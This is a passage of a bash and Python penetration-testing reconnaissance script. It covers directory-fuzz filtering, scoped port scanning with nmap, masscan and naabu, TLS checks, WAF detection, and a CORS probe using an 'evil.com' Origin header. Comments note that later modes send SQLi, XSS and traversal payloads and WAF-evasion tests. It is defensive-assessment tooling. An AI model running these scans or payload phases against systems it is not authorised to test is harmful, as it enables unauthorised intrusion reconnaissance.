    if [[ -n "${TOOLS[ffuf]}" ]]; then
      local apiwltmp="$DOUT/.apiwl.$$"
      { printf '%s\n%s\n' "$CTL1" "$CTL2"; cat "$WL_API"; } > "$apiwltmp"
      # Same treatment as the host sweep: the API pass is ffuf too, so it gets
      # the bar rather than running silently after the main loop has finished.
      bf_run "$DOUT" "ffuf api" "$(( 0 + $(wc -l < "$apiwltmp") ))" \
        "${TOOLS[ffuf]}" -u "$url0/FUZZ" -w "$apiwltmp" -mc all -t "$THREADS" -timeout 8 \
        -rate "$RATE" -H "User-Agent: Mozilla/5.0" \
        -o "$DOUT/${host0//[:\/]/_}.api.ffuf.csv" -of csv
      rm -f "$apiwltmp"
    fi
  fi

  # --- filtering pass -------------------------------------------------------
  local raw_count filtered_count pyout frc
  pyout=$(python3 - "$DOUT" "$CTL1" "$CTL2" <<'PY'
import csv, glob, os, sys
from urllib.parse import urlparse, urlsplit

dout, c1, c2 = sys.argv[1:4]
survivors, baseline_rows, fuzzy, per_host = [], [], [], {}

for fn in sorted(glob.glob(os.path.join(dout, '*.ffuf.csv'))):
    host = os.path.basename(fn).replace('.ffuf.csv', '')
    if host.endswith('.api'):
        host = host[:-4]
        kind = 'api'
    else:
        kind = 'dir'
    try:
        rows = list(csv.reader(open(fn, newline='', encoding='utf-8', errors='replace')))
    except Exception:
        continue
    if not rows:
        continue
    hdr = [h.strip().lower() for h in rows[0]]
    if 'status_code' not in hdr:
        continue                      # not ffuf CSV (or a headerless legacy file)
    i = {h: n for n, h in enumerate(hdr)}
    isz, ist, iw, il, iu, iloc, ifz = (i.get('content_length'), i.get('status_code'),
                                       i.get('content_words'), i.get('content_lines'),
                                       i.get('url'), i.get('redirectlocation'), i.get('fuzz'))
    # A CSV without a FUZZ column cannot be matched against the controls, and
    # indexing a row with None raises instead of skipping.
    if ifz is None or iu is None or ist is None:
        continue
    # Baseline #1: controls captured by ffuf itself — same units as the data,
    # so the comparison is exact by construction.
    ctl_rows = [r for r in rows[1:] if len(r) > ifz and r[ifz] in (c1, c2)]
    ctl_sig = {(r[ist], r[isz], r[iw], r[il]) for r in ctl_rows}
    # Baseline #2: the curl probes. Present even when the answer was 404 —
    # i.e. even when the control never enters ffuf's -mc output at all, which
    # is the healthy case where we still want the baseline on record.
    try:
        _p = open(os.path.join(dout, '.ctl.' + host), encoding='utf-8').read().strip()
        curl_pairs = [x for x in _p.split(',') if x]
    except Exception:
        curl_pairs = []
    curl_sig = set()
    for _pr in curl_pairs:
        _st, _sep, _ln = _pr.partition(':')
        curl_sig.add((_st or '000', _ln if _sep else '0'))
    stable = (len(ctl_sig) == 1) or (len(curl_sig) == 1)
    no404 = bool(curl_sig) and all(s != '404' for s, _ in curl_sig)
    per_host[host] = ('stable' if stable else 'dynamic',
                      sorted(ctl_sig) or sorted(curl_sig),
                      len(rows) - 1, no404)

    for r in rows[1:]:
        if len(r) <= max(x for x in (isz, ist, iw, il, iu) if x is not None):
            continue
        if r[ifz] in (c1, c2):
            continue                                    # drop the controls
        sig = (r[ist], r[isz], r[iw], r[il])
        if sig in ctl_sig:
            baseline_rows.append(r); continue           # == a random path (ffuf units)
        if (r[ist], r[isz]) in curl_sig:
            baseline_rows.append(r); continue           # == a random path (curl units)
        # 3xx whose target is a DIFFERENT resource = router guessing a slug
        if r[ist].startswith('3') and r[iloc]:
            p1 = (urlparse(r[iu]).path or '/').rstrip('/') or '/'
            p2 = (urlparse(r[iloc]).path or '/').rstrip('/') or '/'
            if p1 != p2:
                fuzzy.append(r); continue
        survivors.append(r)

# --- final pass: a 200 that is only the site's own front page --------------
# SPA-style routers answer 200 for unknown *routes*. Their status differs from
# the 404 control, so the tuple filter keeps them — but the body is the site
# index. Compare each 2xx survivor against the site root once.
import hashlib, ssl, urllib.request
_ctx = ssl._create_unverified_context()
_root_cache = {}

def _fetch(u):
    try:
        req = urllib.request.Request(u, headers={'User-Agent': 'Mozilla/5.0'})
        with urllib.request.urlopen(req, timeout=8, context=_ctx) as resp:
            return resp.read()
    except Exception:
        return b''

def _root_of(u):
    root = urlsplit(u)._replace(path='/', query='', fragment='').geturl()
    if root not in _root_cache:
        _root_cache[root] = _fetch(root)
    return _root_cache[root]

_front, _keep = [], []
for r in survivors:
    if not r[ist].startswith('2'):
        _keep.append(r); continue
    body = _fetch(r[iu])
    root = _root_of(r[iu])
    if not body or not root:
        _keep.append(r); continue                      # unknown → keep, be safe
    if hashlib.md5(body).digest() == hashlib.md5(root).digest():
        _front.append(r); continue                     # byte-identical to /
    if (abs(len(body) - len(root)) <= max(int(0.05 * min(len(body), len(root))), 2048)
            and b'<html' in body[:4096].lower()
            and b'<html' in root[:4096].lower()):
        _front.append(r); continue                     # same page, timestamp jitter
    _keep.append(r)
survivors = _keep

# Every rejection is written down with its reason. A filter that silently
# discards most of the raw rows is indistinguishable from a bug, and a report
# that shows only the survivors cannot be audited. (Fixed column positions:
# these are always ffuf 2.3.x CSV rows — FUZZ, url, status_code,
# content_length — and the guard keeps a short row from ever indexing past
# its end.)
with open(os.path.join(dout, 'rejected_dirs.txt'), 'w') as fh:
    for verdict, group in (('BASELINE-MATCHES-RANDOM-PATH', baseline_rows),
                           ('FUZZY-REDIRECT', fuzzy),
                           ('FRONT-PAGE', _front)):
        for r in group:
            if len(r) > 5:
                fh.write(f"{verdict}\t{r[1]}\t{r[4]}\t{r[5]}\n")

out = os.path.join(dout, 'all_dirs.txt')
with open(out, 'w', newline='') as fh:
    w = csv.writer(fh, lineterminator='\n')
    w.writerow(['FUZZ', 'url', 'redirectlocation', 'position', 'status_code',
                'content_length', 'content_words', 'content_lines', 'content_type',
                'duration', 'resultfile', 'Ffufhash'])
    for r in survivors:
        w.writerow(r)

with open(os.path.join(dout, 'baselines.txt'), 'w') as fh:
    fh.write("# control response per host — what a NON-EXISTENT path returns\n")
    fh.write("# host\tstability\tcontrol_signature(status,len,words,lines)\traw_rows\tno_404\n")
    for host, (stab, sig, n, no4) in sorted(per_host.items()):
        s = '; '.join('/'.join(x) for x in sig) or '-'
        fh.write(f"{host}\t{stab}\t{s}\t{n}\t{'yes' if no4 else 'no'}\n")

# hosts that never answered 404 to a random path: on those, "found" cannot be
# distinguished from "this is how the host answers everything"
now404 = [h for h, (stab, sig, n, no4) in per_host.items() if no4]
with open(os.path.join(dout, 'no_404_hosts.txt'), 'w') as fh:
    for h in sorted(now404):
        fh.write(h + '\n')

print(f"  raw={len(survivors)+len(baseline_rows)+len(fuzzy)}  "
      f"kept={len(survivors)}  baseline-matched={len(baseline_rows)}  "
      f"fuzzy-redirect={len(fuzzy)}  front-page={len(_front)}  hosts={len(per_host)}")
if now404:
    print("  hosts that NEVER return 404 (results need human eyes): "
          + ", ".join(sorted(now404)))
PY
  )
  frc=$?
  printf '%s\n' "$pyout" | sed 's/^/  /'
  # The python stage reports how many real ffuf rows it saw (excluding the
  # controls it dropped). Prefer that over `cat | wc`, which counts CSV header
  # lines too and inflates the "raw" figure in the summary.
  raw_count=$(printf '%s' "$pyout" | grep -oE 'raw=[0-9]+' | head -1 | cut -d= -f2)
  raw_count="${raw_count:-0}"
  if [[ $frc -ne 0 ]]; then
    err "dir filter failed (rc=$frc) — keeping unfiltered output"
    cat "$DOUT"/*.ffuf.csv 2>/dev/null | grep -v '^FUZZ,' | sort -u > "$DOUT/all_dirs.txt"
  fi

  # Non-ffuf fallbacks write their own format; append them untouched.
  # NOTE: never `sort -u` the aggregate — ffuf's CSV header row then sorts
  # into the middle of the data and reappears as a bogus "status_code" value
  # in every downstream histogram (it did, in the Nov-4 run).
  if compgen -G "$DOUT/*.raw" > /dev/null; then
    cat "$DOUT"/*.raw 2>/dev/null | grep -v '^#' >> "$DOUT/all_dirs.txt"
  fi
  filtered_count=$(count_lines "$DOUT/all_dirs.txt")
  # One header row is not a finding.
  if head -1 "$DOUT/all_dirs.txt" 2>/dev/null | grep -q '^FUZZ,'; then
    filtered_count=$((filtered_count - 1))
  fi
  info "Directories found: $filtered_count  (from $raw_count raw ffuf rows)"
  rm -f "$DOUT"/.ctl.* "$DOUT"/.wl.* "$DOUT"/.apiwl.* 2>/dev/null

  local nh="$DOUT/no_404_hosts.txt"
  if [[ -s "$nh" ]]; then
    warn "  $(count_lines "$nh") host(s) have no 404 baseline — their results are weak evidence:"
    sed 's/^/      /' "$nh" | head -10
  fi

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "dirs"
}

# ============================================================================
#  PHASE 7 — PORT SCANNING  (attributed, scoped, confirmed)
# ============================================================================
# What went wrong before:
#   * `grep -oE '[0-9]+/open/tcp' masscan.txt | sort -u` threw away the host.
#     open_ports.txt became a bare list of port numbers, so 105 "open ports"
#     could not be attributed to any IP — and the deep scan then ran every one
#     of those ports against every IP in the list, which is where the 39
#     minutes went (44% of the whole run).
#   * masscan's full 1-65535 sweep produced 160 hits; nmap confirmed only 87.
#     The unconfirmed ones were counted as open anyway.
#   * 75 of those hits belonged to ONE address — 107.178.250.77, reverse
#     `bc.googleusercontent.com`, a Google Cloud machine that is not the
#     target. A third party's load balancer was scanned as if it were a host.
#
# So: every IP is reverse-resolved first and labelled OWN / SHARED / UNKNOWN.
# Shared infrastructure (CDN, cloud, PaaS ranges) is not attributable to the
# target and is excluded from the sweep, with its own file so nothing is
# hidden. Candidates are then confirmed by nmap and only `open` rows are
# counted; `filtered` ones go to their own file instead of inflating the total.
phase_ports() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 7: PORT SCANNING ══════════${NC}"
  local IPS="$OUTDIR/live/ips.txt"
  [[ -s "$IPS" ]] || { echo "$TARGET" > "$IPS"; }
  local PDIR="$OUTDIR/ports"
  mkdir -p "$PDIR"

  # --- 1. classify every address before touching a scanner -----------------
  local INSCOPE="$PDIR/ips_inscope.txt" SHARED="$PDIR/ips_shared.txt"
  local SCOPEMAP="$PDIR/ip_scope.txt"
  : > "$INSCOPE"; : > "$SHARED"; : > "$SCOPEMAP"

  # Hostnames and addresses whose reverse DNS names a MULTI-TENANT platform
  # are shared infrastructure: their open ports describe the platform, not the
  # target. Scanning them costs time and returns a third party's services.
  #
  # Deliberately excludes single-tenant providers (DigitalOcean, Linode, Vultr,
  # OVH, Hetzner, Azure VMs): a target's own droplet has a
  # `*.digitalocean.com` PTR too, and skipping it would scan nothing while the
  # report still looked clean. Only platforms that by definition front
  # thousands of unrelated tenants belong here — including the two this very
  # target CNAMEs into (shops.myshopify.com, eapi.sslind.netcorecloud.net).
  local SHARED_RE='cloudflare|cloudfront|akamai|edgekey|edgesuite|fastly|amazonaws|awscloud|1e100|googleusercontent|gstatic|googleapis|incapera|incapsula|sucuri|azurewebsites|azurefd|azureedge|trafficmanager|herokuapp|heroku\.com|shopify|myshopify|netlify|vercel|github\.io|wpengine|pantheon|stackpath|cdn77|edgecast|limelight|hwcdn|netcorecloud'
  # The registrable part of the target — a PTR containing it is proof the
  # address is the target's own. If TARGET is itself an address there is no
  # domain to derive, and guessing one (e.g. "0.1" from 127.0.0.1) would make
  # arbitrary IPs match as OWN.
  local tld="" domain2=""
  if [[ ! "$TARGET" =~ ^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$ && "$TARGET" != *:* ]]; then
    tld="${TARGET##*.}"
    local domain="${TARGET%.*}"
    domain2="${domain##*.}.$tld"
  fi

  local ip ptr cls
  while read -r ip; do
    ip="${ip%%[[:space:]]*}"
    [[ -z "$ip" ]] && continue
    if [[ "$ip" =~ ^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$ || "$ip" == *:* ]]; then
      # Reverse lookup. `getent hosts <ip>` prints "IP NAME" (address FIRST),
      # so awk '{print $1}' returns the address we passed in and every host
      # reads as its own PTR — which silently disabled this whole guard. dig
      # prints the name directly; getent is only the fallback, and when it is
      # used the name is field 2 for a reverse query.
      ptr=$(dig +short -x "$ip" 2>/dev/null | sed 's/\.$//' | grep -v '^$' | tail -1)
      if [[ -z "$ptr" ]]; then
        ptr=$(getent hosts "$ip" 2>/dev/null \
              | awk -v ip="$ip" '{ n = ($1 == ip) ? 2 : 1; print $n }' | head -1)
      fi
      # A "reverse" result equal to the input is not a PTR at all.
      [[ "$ptr" == "$ip" ]] && ptr=""
      ptr="${ptr:-<no-ptr>}"
      if printf '%s' "$ptr" | grep -qiE "$SHARED_RE"; then
        cls="SHARED"
      elif [[ -n "$domain2" ]] && printf '%s' "$ptr" | grep -qiF "$domain2"; then
        cls="OWN"
      elif [[ "$ip" == "$TARGET" ]]; then
        cls="OWN"
      else
        # No proof of ownership, but no proof of a third party either —
        # UNKNOWN stays in scope, because an origin server with no PTR looks
        # exactly like this and skipping it would be the worse error.
        cls="UNKNOWN"
      fi
    else
      ptr="$ip"; cls="OWN"          # it is a name we resolved ourselves
    fi
    printf '%s\t%s\t%s\n' "$ip" "$cls" "$ptr" >> "$SCOPEMAP"
    if [[ "$cls" == "SHARED" ]]; then
      printf '%s\n' "$ip" >> "$SHARED"
    else
      printf '%s\n' "$ip" >> "$INSCOPE"
    fi
  done < "$IPS"

  local n_shared n_scope
  n_shared=$(count_lines "$SHARED"); n_scope=$(count_lines "$INSCOPE")
  if [[ "$n_shared" -gt 0 ]]; then
    warn "Skipping $n_shared shared-infrastructure address(es) (CDN/cloud/PaaS):"
    head -10 "$SHARED" | while read -r sip; do
      printf '      %-40s %s\n' "$sip" "$(grep -m1 -P "^$sip\t" "$SCOPEMAP" 2>/dev/null | cut -f3)"
    done
    info "  full list: ports/ips_shared.txt"
  fi
  if [[ "$n_scope" -eq 0 ]]; then
    warn "No in-scope addresses to scan (every address is shared infrastructure)"
    phase_skip "ports" "all $n_shared addresses are shared/CDN infrastructure"
    return 0
  fi

  # Port set: full 1-10000 plus the long tail of services that live above it.
  # The old `1-65535` was the single largest cost in the run and added no
  # findings that a 10000-port sweep plus this list did not already give.
  local PORTS="${RECON_PORTS:-1-10000,11211,27017,3389,4443,5000,5432,5985,6379,8443,8888,9090,9200,10000,16379,61616}"
  local CAND="$PDIR/candidates.txt"
  : > "$CAND"

  # -sS (SYN) needs raw sockets; without them nmap refuses and the scan comes
  # back empty, which reads as "no open ports" rather than "scan failed".
  # Rather than assume, spend one probe on a closed port: nmap here is granted
  # cap_net_raw and auto-privileges itself even as a normal user, so blindly
  # picking -sT would throw that away, while blindly picking -sS would fail on
  # an unprivileged install.
  local SYN=(-sS)
  if [[ "${EUID:-0}" -ne 0 ]]; then
    SYN=(-sT)
    if [[ -n "${TOOLS[nmap]}" ]] && "${TOOLS[nmap]}" -sS -Pn -n -p 7999 -oG /dev/null \
         127.0.0.1 >/dev/null 2>&1 < /dev/null; then
      SYN=(-sS)
    else
      info "  no raw-socket capability: using TCP connect scan (-sT)"
    fi
  fi

  # naabu is the fastest; masscan is fastest of all but REQUIRES root; nmap
  # works everywhere. Pick the best option that can actually run here instead
  # of assuming a tool that will fail halfway through.
  local scanner=""
  if [[ -n "${TOOLS[naabu]}" ]]; then
    scanner="naabu"
  elif [[ -n "${TOOLS[masscan]}" && "${EUID:-0}" -eq 0 ]]; then
    scanner="masscan"
  elif [[ -n "${TOOLS[nmap]}" ]]; then
    scanner="nmap"
  elif [[ -n "${TOOLS[masscan]}" ]]; then
    scanner="masscan"     # last resort; run_cmd will report the failure
  fi
  if [[ -z "$scanner" ]]; then
    warn "No port scanner available"
    phase_skip "ports" "no port scanner installed"
    return 0
  fi
  info "  discovery tool: $scanner"

  # --- 2. discovery ---------------------------------------------------------
  if [[ "$scanner" == "naabu" ]]; then
    run_cmd "naabu (fast port scan)" "${TOOLS[naabu]}" -l "$INSCOPE" -p "$PORTS" -silent \
      -o "$PDIR/naabu_raw.txt"
    # naabu -silent prints ip:port
    awk -F: 'NF>=2 { p=$NF; ip=$0; sub(":" p "$", "", ip); print ip "\t" p "\ttcp" }' \
      "$PDIR/naabu_raw.txt" 2>/dev/null >> "$CAND"
  elif [[ "$scanner" == "masscan" ]]; then
    run_cmd "masscan" "${TOOLS[masscan]}" -iL "$INSCOPE" -p "$PORTS" --rate=1000 \
      -oG "$PDIR/masscan.txt"
    # "Host: 1.2.3.4 ()  Ports: 80/open/tcp//http///, 443/open/tcp//https///"
    awk '/Host: / {
           ip=$2
           if (match($0, /Ports: [^ ]+/)) {
             s=substr($0, RSTART+7, RLENGTH-7)
             n=split(s, a, ",")
             for (i=1; i<=n; i++) {
               split(a[i], b, "/")
               if (b[2]=="open") print ip "\t" b[1] "\t" b[3]
             }
           }
         }' "$PDIR/masscan.txt" 2>/dev/null >> "$CAND"
  else
    run_cmd "nmap (port discovery)" "${TOOLS[nmap]}" "${SYN[@]}" -T4 -Pn -n -iL "$INSCOPE" \
      -p "$PORTS" -oG "$PDIR/nmap.txt"
    awk '/Host: / {
           ip=$2
           if (match($0, /Ports: [^ ]+/)) {
             s=substr($0, RSTART+7, RLENGTH-7)
             n=split(s, a, ",")
             for (i=1; i<=n; i++) { split(a[i], b, "/"); if (b[2]=="open") print ip "\t" b[1] "\t" b[3] }
           }
         }' "$PDIR/nmap.txt" 2>/dev/null >> "$CAND"
  fi

  # --- 3. confirm: masscan/naabu say "open", nmap decides -------------------
  # Keep the PTR so the result reads as "this address, this port, this name"
  # instead of an unattributable column of numbers.
  local CCONF="$PDIR/candidates_confirmed.txt"
  : > "$CCONF"
  local uniq_ports
  uniq_ports=$(cut -f2 "$CAND" 2>/dev/null | sort -un | tr '\n' ',' | sed 's/,$//')

  if [[ -n "${TOOLS[nmap]}" && -n "$uniq_ports" ]]; then
    log "Confirming $(cut -f2 "$CAND" | sort -un | wc -l) candidate port(s) with nmap..."
    "${TOOLS[nmap]}" "${SYN[@]}" -Pn -T4 -n -iL "$INSCOPE" -p "$uniq_ports" \
      -oG "$PDIR/nmap_confirm.gnmap" >/dev/null 2>&1 < /dev/null || true
    python3 - "$PDIR/nmap_confirm.gnmap" "$SCOPEMAP" "$PDIR/open_ports.txt" \
             "$PDIR/unverified_ports.txt" <<'PY'
import re, sys
gnmap, scopemap, out_open, out_unver = sys.argv[1:5]
scope = {}
try:
    for line in open(scopemap, encoding='utf-8', errors='replace'):
        f = line.rstrip('\n').split('\t')
        if len(f) >= 3:
            scope[f[0]] = (f[1], f[2])
except Exception:
    pass

open_rows, unver_rows = [], []
seen = set()
try:
    lines = open(gnmap, encoding='utf-8', errors='replace')
except Exception:
    lines = []

for line in lines:
    # nmap's gnmap tail varies (`Status:`, `Ignored State:`, or nothing), so
    # grab everything after "Ports:" and trim known trailing sections rather
    # than requiring one exact suffix.
    m = re.match(r'Host: (\S+) \([^)]*\)\s+Ports: (.*)$', line)
    if not m:
        continue
    ip, ports = m.group(1), m.group(2)
    for stop in ('  Status:', '  Ignored State:', '\tStatus:', '\tIgnored State:'):
        idx = ports.find(stop)
        if idx != -1:
            ports = ports[:idx]
    ports = ports.strip()
    if not ports:
        continue
    cls, ptr = scope.get(ip, ('?', ip))
    for entry in ports.split(', '):
        b = entry.split('/')
        if len(b) < 3:
            continue
        port, state, proto = b[0], b[1], b[2]
        key = (ip, port, proto)
        if key in seen:
            continue
        seen.add(key)
        row = f"{ip}\t{port}\t{proto}\t{ptr}"
        if state == 'open':
            open_rows.append(row)
        else:
            unver_rows.append(f"{row}\t{state}")

open_rows.sort(key=lambda r: (r.split('\t')[3], int(r.split('\t')[1])))
unver_rows.sort(key=lambda r: (r.split('\t')[3], int(r.split('\t')[1])))
open(out_open, 'w').write('\n'.join(open_rows) + ('\n' if open_rows else ''))
open(out_unver, 'w').write('\n'.join(unver_rows) + ('\n' if unver_rows else ''))
print(f"  confirmed open: {len(open_rows)}   not open (filtered/closed): {len(unver_rows)}")
PY
  else
    # No nmap to confirm with: keep the candidates but label them as such so
    # nobody reads an unverified list as a verified one.
    python3 - "$CAND" "$SCOPEMAP" "$PDIR/open_ports.txt" <<'PY'
import sys
cand, scopemap, out = sys.argv[1:4]
scope = {}
try:
    for line in open(scopemap, encoding='utf-8', errors='replace'):
        f = line.rstrip('\n').split('\t')
        if len(f) >= 3:
            scope[f[0]] = f[2]
except Exception:
    pass
rows, seen = [], set()
try:
    for line in open(cand, encoding='utf-8', errors='replace'):
        f = line.rstrip('\n').split('\t')
        if len(f) < 3:
            continue
        key = (f[0], f[1], f[2])
        if key in seen:
            continue
        seen.add(key)
        rows.append(f"{f[0]}\t{f[1]}\t{f[2]}\t{scope.get(f[0], '?')}")
except Exception:
    pass
open(out, 'w').write('\n'.join(rows) + ('\n' if rows else ''))
print(f"  discovery candidates: {len(rows)} (UNCONFIRMED — no nmap)")
PY
    : > "$PDIR/unverified_ports.txt"
    warn "  no nmap available — ports are UNCONFIRMED discovery results"
  fi

  local oc uc
  oc=$(count_lines "$PDIR/open_ports.txt"); uc=$(count_lines "$PDIR/unverified_ports.txt")
  if [[ "$oc" -gt 0 ]]; then
    info "Open ports confirmed: $oc"
    head -25 "$PDIR/open_ports.txt" | sed 's/^/    /'
    [[ "$uc" -gt 0 ]] && info "  not open (filtered/closed): $uc → ports/unverified_ports.txt"
  else
    info "No open ports confirmed on $n_scope in-scope address(es)"
  fi

  # --- 4. deep scan ONLY the confirmed set ----------------------------------
  if [[ -n "${TOOLS[nmap]}" && "$oc" -gt 0 ]]; then
    log "Deep scan on confirmed ports..."
    local deep_ports
    deep_ports=$(cut -f2 "$PDIR/open_ports.txt" | sort -un | tr '\n' ',' | sed 's/,$//')
    "${TOOLS[nmap]}" -sV -sC -T4 -Pn -n -iL "$INSCOPE" -p "$deep_ports" \
      -oN "$PDIR/nmap_deep.txt" >/dev/null 2>&1 < /dev/null || true
  fi

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "ports"
}

# ============================================================================
#  PHASE 8 — SSL/TLS ANALYSIS
# ============================================================================
phase_ssl() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 8: SSL/TLS ANALYSIS ══════════${NC}"
  local OUT="$OUTDIR/scan/ssl"

  if [[ -n "${TOOLS[testssl.sh]}" ]]; then
    run_cmd "testssl.sh" "${TOOLS[testssl.sh]}" --parallel --quiet --severity "LOW" \
      --file "$OUTDIR/live/urls.txt" -oJ "$OUT" 2>/dev/null
  elif [[ -n "${TOOLS[sslscan]}" ]]; then
    run_cmd "sslscan" bash -c "${TOOLS[sslscan]} $TARGET > $OUT.txt 2>&1"
  else
    log "Manual SSL check via openssl..."
    echo | timeout 10 openssl s_client -connect "$TARGET:443" -servername "$TARGET" 2>/dev/null | \
      openssl x509 -noout -text 2>/dev/null > "$OUT.txt"
  fi

  # Record that this phase genuinely executed (see phase_stat).
  phase_done "ssl"
}

# ============================================================================
#  PHASE 9 — WAF DETECTION
# ============================================================================
# waf_verdict <baseline_code> <headers_file> <wafw00f_file> <detector_status>
# Echo exactly one line: STATE<TAB>reason. detector_status is:
#   ok      wafw00f ran and produced an answer (positive OR "no WAF")
#   failed  wafw00f is installed but produced nothing usable
#   absent  wafw00f is not installed
#
# WHY THREE STATES EXIST: the reviewed run had `scan/waf.txt` at 0 bytes
# (wafw00f exit 1) while the target answered with `server: cloudflare` and
# `cf-ray`, and REPORT.md rendered "WAF present | 0" — absence of detector
# output presented as proof of absence. NOT_DETECTED is therefore only
# reachable when the baseline probe itself succeeded AND no CDN/WAF
# signature is present AND a detector actually answered; everything else is
# either DETECTED or UNKNOWN.
waf_verdict() {
  local code="$1" hdrs="$2" waf="$3" status="$4"
  local sigline="" first=""

  case "$status" in ok|failed|absent) ;; *) status="absent" ;; esac

  # 1. wafw00f positive identification — direct evidence, wins outright.
  #    A non-empty file that merely says "no WAF" is NOT a detection.
  if [[ -s "$waf" ]] && ! grep -qiE 'no waf|no firewall|not detected' "$waf"; then
    first=$(grep -m1 '[^[:space:]]' "$waf" 2>/dev/null | tr -d '\r' | cut -c1-60)
    printf 'DETECTED\twafw00f: %s\n' "${first:-positive detection}"
    return 0
  fi

  # 2. The baseline probe itself must have produced a real HTTP code. 000
  #    means curl never got a response — no headers, no evidence either way.
  if [[ ! "$code" =~ ^[0-9]{3}$ || "$code" == "000" ]]; then
    printf 'UNKNOWN\tbaseline probe failed (no HTTP response)\n'
    return 0
  fi

  # 3. CDN/WAF signature in the FULL baseline headers (kept separate from
  #    the filtered security_headers.txt, which does not capture cf-ray).
  #    The pattern is byte-identical to origin_cdn_sig()'s (line ~3495):
  #    if one changes, change both — diverging would let Phase 9 and Phase 16
  #    disagree about the same target.
  if [[ -f "$hdrs" ]]; then
    sigline=$(grep -iE '^(cf-ray|x-amz-cf-id|x-fastly-request-id|x-sucuri-id|x-akamai-|x-cache:|server: cloudflare|server: cloudfront|server: akamai|server: fastly|via: .*varnish)' "$hdrs" 2>/dev/null | head -1 | tr -d '\r')
  fi
  if [[ -n "$sigline" ]]; then
    if [[ "$status" == "ok" ]]; then
      # Detector answered and the headers carry the signature: classified.
      printf 'DETECTED\tCDN/WAF signature in baseline headers: %s\n' "$(printf '%s' "$sigline" | cut -c1-60)"
    else
      # THE GAP THIS FUNCTION EXISTS FOR: a signature we saw but no working
      # detector to classify it — must not render as a clean 0.
      printf 'UNKNOWN\tCDN/WAF signature in baseline headers: %s — detector %s, not positively classified\n' \
        "$(printf '%s' "$sigline" | cut -c1-60)" "$status"
    fi
    return 0
  fi

  # 4. Clean baseline, no signature: only a detector that actually answered
  #    may turn this into NOT_DETECTED. "failed/absent" means nobody checked.
  if [[ "$status" == "ok" ]]; then
    printf 'NOT_DETECTED\t\n'
  else
    printf 'UNKNOWN\tno CDN/WAF signature, but detector %s — absence of evidence is not evidence of absence\n' "$status"
  fi
  return 0
}

# waf_verdict_label — render scan/waf_verdict.txt for the summary table as
# `STATE — reason` (pipe characters in the reason escaped, or they would
# break the Markdown row). Falls back to the plain line-count stat when no
# verdict file exists (runs made before this fix), which still renders
# "skipped" for a phase marker that is absent or records a skip.
waf_verdict_label() {
  local f="$OUTDIR/scan/waf_verdict.txt" state="" reason=""
  if [[ -s "$f" ]]; then
    IFS=$'\t' read -r state reason < "$f" || true
    if [[ -n "$state" ]]; then
      if [[ -n "${reason:-}" ]]; then
        reason=${reason//|/\\|}
        printf '%s — %s' "$state" "$reason"
      else
        printf '%s' "$state"
      fi
      return 0
    fi
  fi
  phase_stat waf "$OUTDIR/scan/waf.txt"
}

phase_waf() {
  echo -e "\n${BOLD}${BLUE}══════════ PHASE 9: WAF DETECTION ══════════${NC}"

  # Baseline probe: a FULL header response (kept separate from the filtered
  # security_headers.txt below, which drops cf-ray and friends) plus its HTTP
  # code. This is the evidence the verdict needs when wafw00f fails — an empty
  # waf.txt alone cannot say "no WAF" vs "no answer".
  local bl_code
  bl_code=$(curl -skI --connect-timeout 5 --max-time 15 \
    -o "$OUTDIR/scan/baseline_headers.txt" -w '%{http_code}' "https://$TARGET" 2>/dev/null)
  # Empty / 000 / non-3-digit all mean curl never got a response;
  # waf_verdict() is the single place that interprets that (keep the raw
  # value so the helper's rule is what tests exercise).

  local waf_file="$OUTDIR/scan/waf.txt"
  local detector="absent"
  if [[ -n "${TOOLS[wafw00f]}" ]]; then
    detector="failed"   # pre-set: an empty file AFTER the run IS a failure
    # Truncate first so a stale file from an earlier run can never be read
    # as this run's detection when wafw00f then fails to write anything.
    : > "$waf_file"
    run_cmd "wafw00f" bash -c "${TOOLS[wafw00f]} https://$TARGET -o $OUTDIR/scan/waf.txt 2>/dev/null"
    # Non-empty output means wafw00f answered — either a positive ID or an
    # explicit "no WAF"; waf_verdict() tells those two apart.
    [[ -s "$waf_file" ]] && detector="ok"
    [[ -f "$waf_file" ]] && head -5 "$waf_file"
  fi

  local verdict
  verdict=$(waf_verdict "$bl_code" "$OUTDIR/scan/baseline_headers.txt" "$waf_file" "$detector")
  printf '%s\n' "$verdict" > "$OUTDIR/scan/waf_verdict.txt"
  log "WAF verdict: ${verdict%%$'\t'*}"

  # Manual header check
  log "Checking security headers..."
  curl -skI --connect-timeout 5 --max-time 15 "https://$TARGET" 2>/dev/null | grep -iE \
    '(strict-transport-security|content-security-policy|x-frame-options|x-content-type-options|referrer-policy|permissions-policy|x-xss-protection|server|x-powered-by|x-aspnet)' \
    > "$OUTDIR/scan/security_headers.txt"
  info "Security headers captured: $(count_lines "$OUTDIR/scan/security_headers.txt")"

  # CORS check
  log "CORS misconfiguration check..."
  curl -skI --connect-timeout 5 --max-time 15 -H "Origin: https://evil.com" "https://$TARGET" 2>/dev/null | grep -i 'access-control' \
    > "$OUTDIR/scan/cors.txt"
  [[ -s "$OUTDIR/scan/cors.txt" ]] && warn "CORS headers present — check for ACAO reflection"

  # --- WAF evasion scoring (full mode only) -------------------------------
  # gotestwaf and waf-bypass SEND attack payloads (SQLi/XSS/Trav payloads
  # etc.), so they are gated to `full`.
  #
  # Be precise about what the modes mean, because getting this wrong reads as
  # "safe" when it isn't:
  #   passive  benign requests only   (enum + archives + fingerprint)
  #   quick    benign requests only   (adds probing, ports, SSL, WAF detect)
  #   active   ATTACK PAYLOADS        — nuclei templates (Phase 11), LFI /
  #            traversal payloads (Phase 13), nomore403 bypass payloads (15).
  #            `active` was previously documented as making only benign
  #            requests; that was false, and the false claim is the dangerous
  #            direction. Anyone choosing a mode to respect a strict RoE must
  #            know payloads begin at `active`, not at `full`.
  #   full     active + WAF evasion scoring below.
  if [[ "$MODE" == "full" ]]; then
    if [[ -n "${TOOLS[gotestwaf]:-}" ]]; then
      local assets gcfg gtc
      assets=$(find_gotestwaf_assets || true)
      if [[ -n "$assets" ]]; then
        gcfg=${assets%%$'\t'*}; gtc=${assets#*$'\t'}
        local gdir="$OUTDIR/scan/gotestwaf"
        mkdir -p "$gdir"

        # Detect the scheme rather than assuming https. gotestwaf exits 1
        # instantly on an http-only host ("server gave HTTP response to HTTPS
        # client") and — because of `--quiet` below — produced a 0-byte log, so
        # the failure was indistinguishable from "no findings".
